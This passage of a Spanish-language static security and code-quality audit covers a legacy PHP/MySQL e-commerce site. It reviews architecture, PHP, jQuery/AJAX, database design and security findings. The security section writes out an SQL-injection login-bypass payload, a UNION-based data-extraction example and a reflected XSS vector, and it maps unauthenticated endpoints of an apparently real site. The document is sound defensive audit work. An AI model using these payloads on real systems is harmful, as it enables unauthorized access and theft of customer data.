        P4["Endpoints AJAX (11)<br/>ajax_contenido_*.php<br/>SIN guarda de sesión"]
        P5["Generadores de fragmentos<br/>js_despliega_art.php, js_estados.php"]
        P6["Generadores de correo<br/>mail_*.php + PHPMailer 5.2.16"]
        P7["Utilidades copiadas<br/>GetSQLValueString x66<br/>isAuthorized x22"]
        P8["Conexión global<br/>Connections/conexion.php"]
        P9["CSS inline<br/>menu.php + estilos.php"]
    end

    subgraph Datos["Persistencia"]
        D1[("MySQL: fonartecommerce<br/>24 tablas InnoDB<br/>solo PK · 0 FK · 0 índices")]
        D2["img/caratulas/<br/>1 517 archivos · 640 MB"]
        D3["script_BD/fonartecommerce.sql<br/>dump público 2.27 MB"]
    end

    subgraph Externos["Servicios externos"]
        E1["reCAPTCHA v2<br/>file_get_contents"]
        E2["SMTP DreamHost<br/>sub4.mail.dreamhost.com:587"]
        E3["Google Fonts · Facebook SDK<br/>Twitter widgets · PayPal"]
    end

    B1 --> R1
    B2 --> P4
    B2 --> P5
    B4 --> P2
    R1 --> P1
    R1 --> P2
    R1 --> P3
    R2 --> P1
    P1 --> P7
    P2 --> P7
    P3 --> P7
    P4 --> P7
    P7 --> P8
    P8 -->|"mysqli_* concatenado<br/>sin preparadas"| D1
    P1 -->|"URL directa de imagen<br/>sin variantes"| D2
    P3 -->|"INSERT/UPDATE<br/>sin transacción"| D1
    P4 -->|"INSERT/UPDATE/DELETE<br/>sin autenticación"| D1
    P2 -->|"precio tomado de $_GET"| D1
    P6 --> E2
    P2 --> E1
    P1 --> E3
    P9 --> B1
    D3 -.->|"descarga HTTP directa"| B1
    P3 -.->|"inferido: cron no versionado"| P6
    Apache -.->|"inferido: sin caché ni compresión"| B1
```

**Leyenda de confianza:** todas las relaciones son verificadas en código salvo las marcadas
como *inferidas* en las etiquetas. La relación «`.git` accesible desde el webroot» no se dibuja
porque depende de la configuración del servidor (SEC-022, Probable).

---

## 8. Análisis de PHP

### 8.1 Separación de responsabilidades

**Inexistente.** Un archivo típico (`producto_detalle.php`, 584 líneas) contiene, en orden:
consulta SQL, lógica de negocio del carrito, validación, emisión de HTML, CSS inline, JavaScript
inline y cierre de resultados. No hay funciones de dominio: **0 funciones propias de negocio**
frente a 66 copias de un *helper* y 22 de otro.

El 100 % de los `INSERT`/`UPDATE` se ejecuta en el mismo archivo que emite la vista, y la
respuesta al usuario se produce con `window.location` inyectado en HTML
(`<script type="text/javascript">window.location="..."</script>`), lo que impide cualquier
separación entre controlador y vista y rompe el flujo HTTP (no se emite `Location`, se emite un
`200` con JavaScript).

### 8.2 Duplicación

| Elemento duplicado | Copias | Consecuencia |
|---|---|---|
| `GetSQLValueString()` | 66 | Un cambio de escapado exige editar 66 archivos |
| `isAuthorized()` + bloque de guarda | 22 | Un cambio de política de acceso exige editar 22 archivos |
| Bloque `SELECT` de 22 columnas de `productos` | 5 | Cambiar una columna exige 5 ediciones |
| Bloque `<head>` completo (metas, CSS, reset) | ~40 | Metadatos inconsistentes entre páginas |
| Envío de correo con PHPMailer | 14 archivos (9 `mail_*.php` + 4 `email_*.php` + `prueba.php`) | Configuración SMTP replicada |
| Definición de `GetSQLValueString` **dos veces en el mismo archivo** | 5 archivos | Código muerto y confusión (PHP-003) |

### 8.3 Funciones extensas y responsabilidades múltiples

Sin funciones extensas (casi no hay funciones), pero **archivos** con demasiadas
responsabilidades:

| Archivo | Líneas | Responsabilidades |
|---|---|---|
| `firelinkPlantillav1.php` | ~1 100 | 3 consultas, lógica de precios, reproducción, HTML, 3 CSS, JS |
| `admin_ver_producto.php` | 30.6 KB | Autenticación, consulta, `UPDATE` de 30 campos, subida de archivos, formulario |
| `pago.php` | 23.6 KB | Consulta de pedido, cupones, cálculo de total, HTML, PayPal |
| `producto_detalle.php` | 584 | Detalle, "te puede interesar", alta de carrito, SEO de URL, HTML |

### 8.4 Variables globales y dependencias implícitas

- Cuatro variables globales de configuración procedentes de `Connections/conexion.php`, usadas
  sin contrato ni comprobación en 68 archivos.
- `$ruta_absoluta` procedente de `rutas_absolutas.php`, incluida **dentro de `menu.php:88` y
  `pie.php:18`**, no por la página: si una página no incluye el menú (por ejemplo `estampa.php`),
  `$ruta_absoluta` no está definida y las URL quedan relativas. Es una dependencia implícita
  difícil de detectar.
- `$row_*` y `$totalRows_*` son variables globales de facto compartidas entre bloques sin
  reinicialización: en `index.php` el mismo nombre `$ruta_caratula` se reutiliza en cuatro
  bucles distintos (`:322`, `:374`, `:429`, `:477`), con el riesgo de arrastrar el valor del
  bucle anterior si una condición falla.

### 8.5 Inclusión de archivos

- 68 × `require_once('Connections/conexion.php')` con **ruta relativa al directorio de trabajo**:
  los archivos solo funcionan si se invocan desde la raíz del sitio.
- `include("menu.php")` y `include("pie.php")` sin `require` ni comprobación de existencia:
  si falta el archivo, la página continúa silenciosamente sin menú.
- `include_once("estilos.php")` desde `menu.php`: acopla la hoja de estilos al menú.
- `require` **dentro del flujo condicional** (`procesa.php:28`, dentro del `if` de captcha
  válido): la conexión a la base solo se abre cuando el captcha pasa, lo que impide cualquier
  manejo de error estructurado.

### 8.6 Manejo de errores y excepciones

- **0** bloques `try`/`catch`, **0** `set_exception_handler`, **0** `error_log`.
- **267** `or die(mysqli_error($conexion))` (SEC-024).
- `mysqli_query` sin comprobación en ~10 sitios (`admin_precios.php:126`,
  `ajax_contenido_ticket.php:159`, etc., donde el resultado se ignora).
- `mysqli_connect(...) or trigger_error(mysqli_error($conexion), E_USER_ERROR)`
  (`Connections/conexion.php:12`): si la conexión falla, `$conexion` es `false` y
  `mysqli_error(false)` genera un error de tipo adicional que enmascara la causa real.

### 8.7 Validación de entradas

- No hay validación centralizada. Los patrones observados son:
  - **Ninguna validación** en la mayoría de lecturas: `$_GET['categoria']`, `$_GET['genero']`,
    `$_GET['letra']`, `$_GET['id_producto']`, `$_GET['cupon']`, `$_POST['fecha_inicio']`.
  - **Validación por conversión** implícita a través de `GetSQLValueString(..., "int")` —que sí
    aplica `intval()`— pero **solo cuando se usa**; hay ~45 sitios que no lo usan.
  - **Validación solo en el cliente**: `valida_registro.js`, `valida_direccion_nueva.js`,
    `valida_cupon_*.js`, y `valida_psw.php` (archivo huérfano que valida contraseñas únicamente
    con JavaScript y ni siquiera es invocado por el sistema).
- `filter_input()`: **0 usos**, pese a estar recomendado en el `README.md`.

### 8.8 Escapado de datos al generar HTML

- **204** `echo $row_*[...]` sin escapar.
- **24** usos de `htmlspecialchars`/`htmlentities` en todo el árbol.
- El escape se aplica, además, en lugares poco útiles (`htmlentities($_SERVER['QUERY_STRING'])`
  en `ajax_contenido_borra_prod.php:36`) y **no** en los puntos de riesgo real (atributos `value`,
  títulos, nombres de usuario).

### 8.9 Consultas preparadas

**Cero.** 0 `mysqli_prepare`, 0 `bind_param`, 0 `->prepare(`. El único intento de escape está
**comentado** en 60 archivos:

```php
#$theValue = function_exists("mysql_real_escape_string") ? mysql_real_escape_string($theValue) : mysql_escape_string($theValue);
```
(`index.php:10`, `login.php:15`, `catalogo.php:15`, …)

La consecuencia es doble: (a) existe inyección SQL; (b) el código **parece** que escapa, lo que
explica por qué el problema ha persistido sin detectarse (SEC-019).

### 8.10 Sesiones

- `session_start()` sin parámetros en 43 archivos; **0** `session_set_cookie_params`,
  **0** `HttpOnly`, **0** `SameSite`, **0** `session_regenerate_id` activo
  (la llamada está **comentada** en `login.php:67`).
- `admin_categorias.php` llama `session_start()` **dos veces** (líneas 3 y 9): segunda llamada
  genera `Notice: A session had already been started`.
- Se almacena la **fila completa del usuario, incluida la contraseña**, en
  `$_SESSION['USUARIO_ECOMMERCE']` (`cuenta.php:84`) y en `$_SESSION['USUARIO']` (`login.php:72`).
- Cierre de sesión por `unset` selectivo sin `session_destroy()` (`salir.php:10-14`).

### 8.11 Gestión de archivos subidos

Cuatro manejadores (`sube_foto_portada.php`, `sube_foto_secundaria.php`, y sus variantes
`*_play.php`), sin autenticación, sin CSRF, sin límite de tamaño explícito, sin validación de
contenido real y con el nombre original concatenado en la ruta (SEC-020). La validación se
limita a la extensión de una lista blanca:

```php
$ext_permitidas1 = array('png','PNG','jpg','JPG','jpeg','JPEG');
$extension1 = end(explode('.', $nombre1));
$ext_correcta1 = in_array($extension1, $ext_permitidas1);
```

### 8.12 Configuración de errores en producción

No verificable (no hay `php.ini`). Lo que sí es verificable: el código **provoca** la exposición
de errores del motor mediante `die(mysqli_error())` en 267 puntos, independientemente de la
configuración del servidor.

### 8.13 Compatibilidad con la versión de PHP y obsolescencias

Ver §16 para el detalle. Resumen: el código **no es compatible** con PHP 7+ por tres motivos
independientes (llamadas a `mysql_*` ejecutables, etiquetas cortas, API de PHPMailer 5.2.16) y
presenta 238 usos de funciones **deprecadas** en PHP 8.2 y **eliminadas** en PHP 9.

### 8.14 Acoplamiento entre módulos

- Vertical: cada página duplica el acceso a la misma tabla, sin repositorio.
- Horizontal: `producto_detalle.php` escribe en `carrito`, que es leído por `menu.php`,
  `carrito.php`, `mi_perfil.php` y `ajax_contenido_selecciona_dir.php`; el contrato es la
  **forma de la tabla**, no una interfaz. Cambiar una columna de `carrito` rompe 6 archivos.
- El flujo de compra depende de **estado en sesión** (`$_SESSION['PEDIDO_NUEVO']`,
  `$_SESSION['CARRITO_TEMP']`) cuyo ciclo de vida no está gestionado (no se limpia al abandonar).

---

## 9. Análisis de JavaScript, jQuery y AJAX

### 9.1 Inventario y dependencias

| Archivo | Función | Estado |
|---|---|---|
| `js/jquery.js` (1.11.1) | Biblioteca base | Cargada por todas las páginas; versión obsoleta |
| `jquery.js` (raíz, 1.6.4) | Copia antigua | Sin uso confirmado; 90 KB de peso muerto |
| `js/bootstrap.js` / `.min.js` | Componentes UI | Cargado |
| `js/valida_registro.js`, `js/valida_direccion_nueva.js` | Validación de formularios | En uso |
| `js/valida_cupon_new.js`, `valida_cupon_edit.js`, `valida_cupon_aplicarlo.js` | Validación de cupones | En uso (los dos primeros son idénticos en tamaño: 6 171 bytes) |
| `js/ticket_handler.js` | Carga de tickets por `XMLHttpRequest` | **Nuevo**, con caché en `Map` y `Promise` |
| `js/main.js` | Reproduce el comportamiento de una plantilla de terceros | Pertenece a `Plantillas/`; no corresponde al sitio |
| `js/index.php` | **JavaScript guardado con extensión `.php`** | Ejecuta PHP y devuelve un ejemplo de validación |
| `js/prueba.js`, `funciones.js` (raíz) | Restos | `funciones.js` contiene comentarios HTML dentro de JS: **no es JavaScript válido** |

### 9.2 Dependencia duplicada de jQuery

`login.php` carga jQuery **dos veces**:

```html
<script src="//code.jquery.com/jquery-1.12.0.min.js"></script>   <!-- :139, 1.12.0 -->
...
<script src="js/jquery.js"></script>                              <!-- :233, 1.11.1 -->
```

La segunda carga **sobrescribe** la primera: los complementos registrados sobre 1.12.0 se
pierden. Además, ambas versiones están afectadas por vulnerabilidades publicadas de XSS en
`.html()`, `$.ajax` y `jQuery.parseHTML` (JS-001).

### 9.3 Manejadores de eventos

- El patrón dominante es `$('#id').keyup(function(){ $('#destino').load(url + valor) })`
  **sin *debounce*, sin cancelación de la petición anterior y sin estado de carga**.
  Ejemplos: `novedades.php:98`, `lanzamientos.php:103`, `d_semana.php:96`, `en_detalle.php:97`,
  `admin_nuevo_otro.php:344,391`, `form_nueva_direccion.php:159`.
- Consecuencia directa: **una consulta SQL por pulsación de tecla**. Escribir «Fonarte» (7
  caracteres) genera 7 peticiones, cada una con un `LIKE '%…%'` sobre 1 500 filas.
- No hay `off()` ni *namespacing* de eventos en los modales: cada vez que se abre un modal se
  vuelve a registrar el manejador correspondiente (JS-002).

### 9.4 Peticiones AJAX y formatos de respuesta

| Origen | Endpoint | Método | Respuesta | ¿Autenticado? |
|---|---|---|---|---|
| `admin_productos.php:388` | `ajax_contenido_borra_prod.php` | GET (HTML) / POST (UPDATE) | HTML | **No** |
| `admin_firelinkPlaylist.php:352` | `ajax_contenido_borra_prod.php` | ídem | HTML | **No** |
| `admin_productos_otros.php:350` | `ajax_contenido_borra_prod_otro.php` | GET+POST | HTML | **No** |
| `admin_categorias.php:309` | `ajax_contenido_categoria.php` | GET+POST | HTML | **No** |
| `admin_generos.php:342` | `ajax_contenido_genero.php` | GET+POST | HTML | **No** |
| `admin_precios.php:352` | `ajax_contenido_precio.php` | GET+POST | HTML | **No** |
| `admin_precio_envios.php:288` | `ajax_contenido_precio_envio.php` | GET+POST | HTML | **No** |
| `bienvenida.php:234` | `ajax_contenido_ticket.php` | GET (+POST/GET de estado) | HTML | **No** |
| `direcciones_envio.php:310` | `ajax_contenido_borra_dir.php` | GET+POST | HTML | Cliente |
| `direcciones_envio.php:318` | `ajax_contenido_selecciona_dir.php` | GET+POST | HTML | Cliente |
| `cuenta.php:238` | `js_registrate.php` | GET | HTML | No |
| `js/ticket_handler.js:17` | `ajax_contenido_ticket.php` | GET | Intenta JSON, cae a HTML | **No** |

**Todas las respuestas son HTML, no JSON.** El cliente no puede distinguir éxito de error salvo
por la forma del HTML recibido. `js/ticket_handler.js:27-39` lo hace explícito: intenta
`JSON.parse` y, al fallar, inyecta el texto como HTML.

### 9.5 Traza de extremo a extremo n.º 1 — Borrado de producto desde la administración

```
[1] admin_productos.php:388
       $('#contenido_borra_prod').load('ajax_contenido_borra_prod.php?id_producto=' + id_producto)
[2] Apache → ajax_contenido_borra_prod.php
       (no hay session_start ni comprobación de sesión)
[3] Línea 94:  SELECT ... FROM productos LEFT JOIN ... WHERE productos.id=$_GET['id_producto']
       → SQL construido por concatenación directa (SEC-012)
[4] Renderiza el modal con el nombre del producto, sin escapar (líneas 109, 118-125) → XSS (SEC-014)
[5] El usuario pulsa «Sí» → POST a la misma URL con MM_update=form1
[6] Líneas 41-49: UPDATE productos SET prendido=0 WHERE id=intval($_POST['id_producto'])
       → escritura SIN autenticación y SIN CSRF (SEC-009, SEC-018)
[7] Responde con <script>window.location="admin_productos.php?alerta=7"</script>
```

**Conclusión de la traza:** el control de acceso existe únicamente en la página que abre el
modal; el endpoint que ejecuta la escritura es alcanzable de forma anónima. Un atacante no
necesita el panel: basta un `POST` a `ajax_contenido_borra_prod.php`.

### 9.6 Traza de extremo a extremo n.º 2 — Alta de producto en el carrito y precio

```
[1] producto_detalle.php:  el enlace «Agregar» incluye el precio como parámetro de URL
[2] GET producto_detalle.php?add_carrito=1&id_producto=…&id_producto_fonarte=…&precio=…
       &artista=…&album=…&url_seo=…
[3] Líneas 205-218: INSERT INTO carrito (... precio ...) VALUES (...intval($_GET['precio'])...)
       → el precio lo aporta el cliente, no la tabla `precios` (SEC-017)
[4] ajax_contenido_selecciona_dir.php:248  SELECT * FROM carrito WHERE id_usr=<sesión>
[5] Línea 273: $subtotal_productos += $row_Carrito['cantidad'] * $row_Carrito['precio']
[6] Línea 285: $total = $subtotal + $row_CostoEnvio['precio']
[7] Líneas 288-297: UPDATE pedido SET subtotal_productos=…, total=… WHERE id=<sesión>
[8] pago.php / pago_paypal.php / pago_bancario.php consumen pedido.total
```

**Conclusión de la traza:** el importe del pedido es controlable por el usuario de extremo a
extremo. Es un fallo de integridad comercial, no solo de validación.

### 9.7 Traza de extremo a extremo n.º 3 — Búsqueda incremental de artistas

```
[1] menu_RESPALDO_BUSCADOR.php:226   $('#search').load('.../js_despliega_art.php?buscar=' + buscar)
[2] js_despliega_art.php:219
       SELECT DISTINCT(artista) FROM productos WHERE prendido=1
         AND (artista LIKE '%$_GET[buscar]%') ORDER BY artista, album
       → concatenación directa + comodín inicial (no usa índice) (SEC-012, DB-002)
[3] Devuelve HTML con los nombres de artista, sin escapar
[4] jQuery los inserta con .load() → innerHTML
```

El archivo actualmente en uso (`menu.php`) no incluye esta búsqueda: el buscador vive en un
archivo de respaldo (`menu_RESPALDO_BUSCADOR.php`), lo que significa que **la función de
búsqueda del sitio público está desactivada o duplicada de forma inconsistente**.

### 9.8 Inserción insegura de contenido en el DOM

| Ubicación | Sink | Riesgo |
|---|---|---|
| `js/ticket_handler.js:74` | `modalContent.innerHTML = content` | Inserta el HTML del servidor, que contiene datos de cliente sin escapar (SEC-015) |
| `js/ticket_handler.js:71` | `innerHTML = this.formatTicketContent(content)` | ídem |
| `js/ticket_handler.js:78-86` | Plantilla con `error.message` interpolado | XSS por reflexión del mensaje |
| `js/ticket_handler.js:133-155` | `document.write` con contenido del servidor | Inyección en la ventana de impresión |
| `.load()` en 12 puntos | Sustitución de `innerHTML` con HTML del servidor | Deprecado en jQuery 3 y sink de XSS |

### 9.9 Validación de parámetros y manejo de errores en el cliente

- **Ninguna** llamada a `encodeURIComponent` en las 19 invocaciones de `.load()`: los valores se
  concatenan en crudo (`+buscar`, `+nombre_lanzamientos`). Un carácter `&` o `#` en el nombre de
  un artista rompe la petición; un `%` provoca error de decodificación.
- **Ningún** manejador de error en `.load()` (no hay `.fail()`, `error:` ni `timeout`).
- **Ningún** estado de carga (`spinner`, `disabled`) salvo en `ticket_handler.js`.
- `ticket_handler.js` sí implementa `timeout`, caché y reintento: es el único código front-end
  con calidad moderna del repositorio y **conviene conservarlo como referencia de estilo**.

### 9.10 Operaciones administrativas sin validación suficiente

- El formulario de alta de producto (`admin_nuevo_producto.php`) envía ~25 campos; el servidor
  solo convierte tipos con `GetSQLValueString` y **no valida** longitudes, formato de URL,
  coherencia de género/categoría ni unicidad de `sku`.
- El alta de tarifas de envío (`admin_precio_envios.php:119-134`) inserta sin validar el importe.
- No hay confirmación en servidor de operaciones destructivas: el borrado lógico llega por `POST`
  simple, sin token ni verificación de intención.

## 10. Análisis de base de datos

Fuente analizada: `script_BD/fonartecommerce.sql` (2.27 MB, 11 493 líneas), único artefacto de
esquema disponible. **No se realizó ninguna conexión a base de datos alguna.**

### 10.1 Motor y modelo de datos

- **Motor:** MySQL / MariaDB, todas las tablas `InnoDB` (24/24).
- **Base:** `fonartecommerce`.
- **Tablas:** `carrito`, `categoria`, `cat_otros`, `cat_tallas`, `contacto`, `cupon`,
  `direcciones`, `d_semana`, `envios`, `en_detalle`, `estado`, `estatus_cupones`,
  `estatus_forma_pago`, `genero`, `lanzamientos`, `novedades`, `pais`, `pedido`,
  `pedido_productos`, `precios`, `productos`, `productos_otros`, `usuarios`,
  `usuarios_ecommerce`.
- **Núcleo del dominio:** `productos` ← `pedido_productos` → `pedido` ← `usuarios_ecommerce`;
  `productos` → `genero`, `categoria`, `precios`; `pedido` → `direcciones`, `envios`;
  `carrito` como estado transitorio; `cupon` con `usado_por_pedido`.

### 10.2 Claves, índices y restricciones

**Resultado de la inspección de todas las sentencias `ALTER TABLE` del dump:**

| Elemento | Cantidad | Implicación |
|---|---|---|
| `PRIMARY KEY` | 24 (una por tabla, sobre `id`) | Correcto |
| `FOREIGN KEY` / `CONSTRAINT` | **0** | Sin integridad referencial |
| `UNIQUE` | **0** | `usuarios.usr`, `usuarios_ecommerce.email`, `productos.sku` pueden duplicarse |
| `KEY` / índice secundario | **0** | Toda búsqueda, orden o `JOIN` recorre la tabla completa |

Es un hallazgo de alta severidad **técnica** (no de seguridad): con ~1 500 productos y un
histórico de pedidos, cada `JOIN` de `productos` con `genero`/`categoria` se resuelve por
escaneo completo, y cada consulta del carrito o de un pedido por `id_usuario` recorre la tabla
entera. La magnitud exacta requiere `EXPLAIN` sobre datos de producción (§22, P-04).

### 10.3 Tipos de datos

| Problema | Evidencia | Impacto |
|---|---|---|
| Identificadores foráneos almacenados como `text` | `productos.genero text`, `genero2 text`, `genero3 text`, `clave_precio text` | `JOIN` con conversión implícita: **imposible usar índice** aunque se cree. Comparaciones numéricas como cadena |
| Importes monetarios como `int` | `pedido.total int`, `subtotal_productos int`, `precio_envio int`, `carrito.precio int`, `pedido_productos.precio int` | Precios con centavos se truncan; `"$".$precio.".00"` en la vista confirma que el sistema asume enteros. El `README` los declara `DECIMAL` (documentación divergente) |
| Contraseñas como `text` sin hash | `usuarios.psw text`, `usuarios_ecommerce.psw text` | Texto plano (SEC-008) |
| `estatus` como `int` sin catálogo aplicado | `pedido.estatus int` + `descripcion_estatus text` duplicando información | Estado redundante y desnormalizado; riesgo de incoherencia |
| `productos_otros` duplicando `productos` | 24 columnas equivalentes + `cat_tallas`, `cat_otros` | Dos modelos de producto en paralelo (ARC-005) |

### 10.4 Charset y colación

**13 tablas en `latin1` y 11 en `utf8mb3`**, con columnas que fuerzan `utf8` localmente
(`productos.p`, `productos.promo`, `pedido.*`, `usuarios_ecommerce.*`). Esta mezcla es la causa
raíz de los **238** usos de `utf8_encode()`/`utf8_decode()` en el código: se compensa en PHP lo
que la base no garantiza. El resultado son conversiones en cadena (`utf8_encode(utf8_decode($x))`,
que es una operación **vacía** y por tanto no corrige nada) y doble codificación en puntos como
`procesa.php:62,65` (`utf8_decode(utf8_encode($_POST[...]))`).

Además, `utf8mb3` no soporta emojis ni caracteres fuera del BMP, y `utf8_encode/decode` están
deprecadas desde PHP 8.2 (verificado, T4).

### 10.5 Consultas observadas

| Patrón | Veces | Ubicación representativa | Análisis |
|---|---|---|---|
| `SELECT *` | **150** | `ajax_contenido_borra_prod.php:62`, `reporte_excel.php:53`, `admin_precio_envios.php:138` | Trae columnas que no se usan; impide cubrir índices |
| `ORDER BY RAND()` | **7** | `index.php:65,103,140,177`; `producto_detalle.php:153,184`; `producto_detalle_otro.php:111` | Ordena **todo** el conjunto en cada carga de home |
| Sin `LIMIT` | 4 en home | `index.php:36-65`, `:74-103`, `:111-140`, `:148-177` | Si el administrador marca 200 lanzamientos, se renderizan 200 |
| Conteo con `SELECT *` + `mysqli_num_rows` | 6 | `catalogo.php:46-49`, `:103-106`; `firelink.php:46-50`, `:97` | Materializa todo el conjunto solo para contar |
| `LIKE '%…%'` con comodín inicial | 8 | `js_despliega_art.php:126,147,166,187,219` | No puede usar índice, ni con índice creado |
| Consultas dentro de bucles | 1 confirmada | `ajax_contenido_ticket.php:112,119,128` (3 consultas encadenadas por pedido) | No es N+1 clásico pero multiplica viajes |
| Concatenación de entrada | ~45 | §11.2 | Inyección SQL |
| `mysqli_select_db` redundante | >100 | todas las páginas | Viaje innecesario al servidor por consulta |

### 10.6 Transacciones e integridad

**0 transacciones.** El alta de pedido es una secuencia de sentencias independientes
(`ajax_contenido_selecciona_dir.php`): `INSERT pedido` → `SELECT max(id)` → `DELETE pedido_productos`
→ `UPDATE cupon` → `INSERT pedido_productos` (bucle) → `UPDATE pedido`. Un fallo en cualquier
punto deja: pedido sin líneas, cupón liberado indebidamente o total desactualizado.

El uso de `SELECT max(id)` para recuperar el pedido recién creado (línea 191) es una condición
de carrera: dos compras simultáneas del mismo usuario —o, con el problema de sesión descrito en
§11.7, de usuarios distintos— pueden recibir el mismo `id`.

### 10.7 Gestión de errores de conexión

`Connections/conexion.php:12`:

```php
$conexion = mysqli_connect(...) or trigger_error(mysqli_error($conexion), E_USER_ERROR);
```

`$conexion` aún no existe cuando se evalúa `mysqli_error($conexion)`: si la conexión falla, se
genera un segundo error y no se registra la causa. Sin `mysqli_connect_error()`, sin reintento,
sin mensaje para el usuario.

### 10.8 Credenciales y privilegios

- Local: `root` **sin contraseña** (`conexion.php:7-10`) — aceptable en entorno aislado, peligroso
  si se replica.
- Producción y prueba: usuario y contraseña **en claro y versionados** (`conexion.php:20-39`),
  en un repositorio público (SEC-002).
- No hay evidencia de privilegios mínimos: el usuario de aplicación es propietario del esquema
  (no puede verificarse sin acceso al servidor).

### 10.9 Valoración del modelo

El modelo **cubre el dominio** y es la parte mejor resuelta del sistema. Sus defectos son de
**implementación física**, no de diseño conceptual: faltan índices, sobran columnas `text` donde
debería haber `INT`, los importes deberían ser `DECIMAL`, haría falta una tabla de estados real
en lugar de `descripcion_estatus` libre, y `productos`/`productos_otros` deberían unificarse con
una tabla de variantes. Ninguna de estas correcciones exige rediseño del negocio: son
migraciones incrementales compatibles con el código actual (ver §21).

---

## 11. Seguridad

> **Advertencia:** esta revisión es **exclusivamente estática**. No se ejecutaron ataques, no se
> enviaron solicitudes al sitio en producción y no se extrajo ningún dato. Los escenarios de
> explotación descritos son hipótesis técnicas razonadas a partir del código, no pruebas
> realizadas. **Ningún secreto se reproduce en este documento**; todos los valores aparecen como
> `[REDACTADO]`.

### 11.1 Metodología de la revisión

Se siguieron los 18 ejes exigidos, con la regla de **seguir el flujo completo antes de declarar
una ausencia**: por ejemplo, antes de concluir que los endpoints AJAX carecen de autorización se
verificó que no exista un `auto_prepend_file`, un `.htaccess` en el directorio ni una guarda en
un archivo incluido. No se encontró ninguno de los tres.

Se localizaron secretos con barrido de patrones sobre los 119 archivos PHP de la raíz, sobre los
archivos de configuración y sobre el árbol completo. La fase de descubrimiento de secretos
produjo **4 hallazgos críticos/altos** (§11.9).

### 11.2 Inyección SQL (SEC-006, SEC-007, SEC-012, SEC-013, SEC-019)

**Causa raíz (SEC-019):** la función de escapado está neutralizada en todo el sistema. En 60
archivos, la línea que escapaba fue comentada:

```php
#$theValue = function_exists("mysql_real_escape_string") ? mysql_real_escape_string($theValue) : mysql_escape_string($theValue);
```
(`index.php:10`, `login.php:15`, `catalogo.php:15`, `pago.php:24`, …)

y en el `switch` el caso `"text"` **solo agrega comillas**:

```php
case "text":
  $theValue = ($theValue != "") ? "'" . $theValue . "'" : "NULL";
```

Es decir: `GetSQLValueString($x,"text")` devuelve `'valor'` **sin escapar**. No protege de nada.
De los 5 archivos donde la línea de escape sigue activa, 4 nunca la ejecutan (segunda definición
descartada) y 1 ejecuta una función **inexistente** en PHP 8 (PHP-003).

**Puntos de inyección confirmados por concatenación directa** (45 sitios; los representativos):

| Archivo:línea | Entrada | Contexto SQL | Autenticación |
|---|---|---|---|
| `login.php:57` | `$_POST['usr']`, `$_POST['psw']` | `usr='…' AND psw='…'` | Público |
| `cuenta.php:67` | `$_POST['email']`, `$_POST['psw']` vía `GetSQLValueString` | `email=%s AND psw=%s` | Público |
| `catalogo.php:46,88` | `$_GET['letra']` | `LIKE '…%'` | Público |
| `catalogo.php:103,145,212` | `$_GET['categoria']` | `categoria=…` | Público |
| `generos.php:38,47` | `$_GET['genero']` | `genero=…` | Público |
| `firelink.php:46,74,83,97,124` | `$_GET['letra']`, `$_GET['categoria']` | `LIKE`/`=` | Público |
| `js_despliega_art.php:88,126,147,166,187,219` | 6 parámetros `$_GET` | `LIKE '%…%'` | Público |
| `ajax_contenido_borra_prod.php:94` | `$_GET['id_producto']` | `id=…` | **Ninguna** |
| `ajax_contenido_ticket.php:67,100` | `$_GET['id_pedido']` | `id=…` | **Ninguna** |
| `ajax_contenido_borra_dir.php:41`, `_categoria.php:64`, `_genero.php:64`, `_precio.php:65`, `_precio_envio.php:66`, `_borra_prod_otro.php:59`, `_selecciona_dir.php:50` | identificadores `$_GET` | `id=…` | **Ninguna** |
| `admin_ver_producto.php:162` | `$_GET['id_producto']` | `id=…` | Sesión admin |
| `admin_edita_cupon.php:90`, `ajax_contenido_edita_cupon.php:7` | `$_GET['cupon']` | `codigo='…'` | Sesión admin / **ninguna** |
| `pago.php:115,128,213` | `$_POST['cupon']` | `codigo='…'` | Cliente |
| `reporte_excel.php:53,60,67` | `$_POST['fecha_inicio']`, `['fecha_final']` | `BETWEEN '…' AND '…'` | **Ninguna** |
| `estampa.php:54,129` | `$_GET['id_pedido']` | `id=…` | Sesión admin |
| `form_nueva_direccion.php:43,50` | `$_POST['pais']`, `['estado']` | `id=…` | Cliente |
| `js_estados.php:35` | `$_GET['pais']` | `ubicacionpaisid=…` | Público |
| `ticket_handler.js:17` → `ajax_contenido_ticket.php` | `id_pedido` codificado | `id=…` | **Ninguna** |

**Escenario plausible (SEC-006, el más grave):** `POST /login.php` con
`usr=admin' OR '1'='1' -- &psw=x` construye
`SELECT * FROM usuarios WHERE usr='admin' OR '1'='1' -- ' AND psw='x'`, que devuelve la primera
fila de `usuarios`; `mysqli_num_rows()` ≠ 0 ⇒ `$_SESSION['MM_Username_Panel']` queda establecida
y el atacante entra al panel. La cuenta elegida no requiere conocer la contraseña.

**Escenario plausible (SEC-012):** sobre los endpoints sin autenticación, la inyección no
requiere sesión; `ajax_contenido_ticket.php?id_pedido=1 UNION SELECT ...` permite leer
`usuarios_ecommerce` (con contraseñas en claro) y `usuarios`.

**Recomendación:** migrar el 100 % de las consultas a **sentencias preparadas** de `mysqli`,
empezando por los 10 puntos públicos y los 11 endpoints funcionales sin autenticación; sustituir
`GetSQLValueString` por una capa de datos única; añadir validación de tipo antes de la consulta.
**No es aceptable** como solución intermedia añadir `mysqli_real_escape_string` a mano en 66
archivos duplicados.

### 11.3 Cross-Site Scripting (SEC-014, SEC-015, SEC-016)

**Contexto cuantificado:** 204 emisiones de valores de base de datos sin escapar frente a 24 usos
de `htmlspecialchars`/`htmlentities`.

| Tipo | Ubicación | Vector |
|---|---|---|
| Reflejado | `ajax_contenido_borra_prod.php:109` y `:135` | `$_GET['id_producto']` se imprime en un `<h4>` y en el `value` de un input oculto, sin escapar ⇒ salida del atributo e inyección de script |
| Reflejado | `busqueda.php:126` | `<title><?php echo $_GET['artista']; ?></title>` ⇒ `</title><script>…` |
| Reflejado | `ajax_contenido_borra_dir.php:93`, `_borra_prod_otro.php:114`, `_selecciona_dir.php:311`, `_ticket.php:181,311,323` | Identificadores en atributos `action`/`href` |
| Almacenado (cliente → admin) | `ajax_contenido_ticket.php:270-285` | `$row_Usuario['nombre'|'apepat'|'email']`, `$row_Direccion['calle'|'colonia'|'nombre_recibe'|…]` sin escapar. **El dato lo introduce el cliente en el registro** (`registrate_procesa.php:65-68` inserta `$_POST` sin sanear) |
| Almacenado (admin → público) | 204 puntos, p. ej. `producto_detalle.php:247` (título), `index.php:347` (`artista`/`album`), `admin_ver_producto.php` (30 puntos) | Campos del catálogo |
| DOM | `js/ticket_handler.js:74` | `innerHTML` del HTML del servidor |

